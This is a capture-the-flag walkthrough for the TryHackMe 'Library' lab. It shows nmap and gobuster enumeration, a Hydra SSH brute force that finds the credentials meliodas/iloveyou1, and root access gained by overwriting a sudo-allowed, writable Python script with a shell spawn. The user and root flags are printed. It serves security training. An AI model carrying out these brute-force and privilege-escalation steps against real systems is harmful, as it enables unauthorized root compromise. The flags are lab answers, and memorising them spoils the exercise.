Library - TryHackMe

## 1. Scanning
nmap -sS -n -Pn 10.113.173.186 -sV
Found:

22/tcp open ssh - OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
80/tcp open http - Apache httpd 2.4.18 (Ubuntu)
Service Info: OS: Linux
2. Web Enumeration
Bash
gobuster dir -u http://10.113.173.186 -w /usr/share/wordlists/dirb/common.txt
Found:

/.hta - 403
/.htaccess - 403
/.htpasswd - 403
/images - 301 -> /images/
/index.html - 200
/robots.txt - 200
/server-status - 403
No useful sensitive file, so moved to SSH brute force.

3. SSH Brute Force
Hydra found valid credentials:

Code
[22][ssh] host: 10.113.173.186 login: meliodas password: iloveyou1
Login:

Bash
ssh meliodas@10.113.173.186
User flag:

cat user.txt
6d488cbb3f111d135722c33cb635f4ec
 

4. Privilege Escalation - Enumeration
Bash
sudo -l
Result:

Code
User meliodas may run the following commands on ubuntu:
    (ALL) NOPASSWD: /usr/bin/python* /home/meliodas/bak.py
Meaning:

Can run python ONLY with file /home/meliodas/bak.py
As root
Without password
Checked bak.py:

Bash
ls -l /home/meliodas/bak.py
cat /home/meliodas/bak.py
Original bak.py was a backup script:

Imports os, zipfile
Zips /var/www/html to /var/backups/website.zip
5. Privilege Escalation - Exploitation
Tried GTFOBins first:

Bash
python -c 'import os; os.execl("/bin/sh", "sh")'
Failed with sudo because sudo rule allows only python + bak.py, not python -c.

So overwrote bak.py with:

Bash
echo 'import os; os.execl("/bin/sh", "sh")' > bak.py
cat bak.py
Then executed the allowed command:

Bash
sudo python /home/meliodas/bak.py
Got root shell:

Bash
# bash -i
root@ubuntu:~# cd root
root@ubuntu:/root# whoami
root
root@ubuntu:/root# id


6. Root Flag
Bash
cat root.txt
e8c8c256c35515d1d344e0e0488c617


What was found
Weak SSH password: meliodas / iloveyou1
Sudo misconfiguration: python allowed on bak.py as root
bak.py was writable, allowed code execution as root


Risk
Weak password + sudo rule on writable script = full root compromise.
